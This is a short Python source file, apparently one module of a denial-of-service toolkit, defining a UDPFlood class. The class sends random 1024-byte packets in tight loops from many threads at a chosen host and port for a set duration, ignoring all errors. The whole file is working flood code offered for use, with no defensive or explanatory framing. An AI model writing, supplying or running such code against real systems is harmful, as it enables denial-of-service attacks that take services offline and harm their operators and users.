# methods/udp_flood.py
import socket
import random
import threading
import time

class UDPFlood:
    def __init__(self, target, port, duration, threads):
        self.target = target
        self.port = port
        self.duration = duration
        self.threads = threads
        self.running = False
        
    def flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(0)
        
        packet = random._urandom(1024)
        
        while self.running:
            try:
                for _ in range(100):
                    sock.sendto(packet, (self.target, self.port))
            except:
                pass
    
    def start(self):
        self.running = True
        threads = []
        
        for _ in range(self.threads):
            t = threading.Thread(target=self.flood)
            t.daemon = True
            threads.append(t)
            t.start()
        
        time.sleep(self.duration)
        self.running = False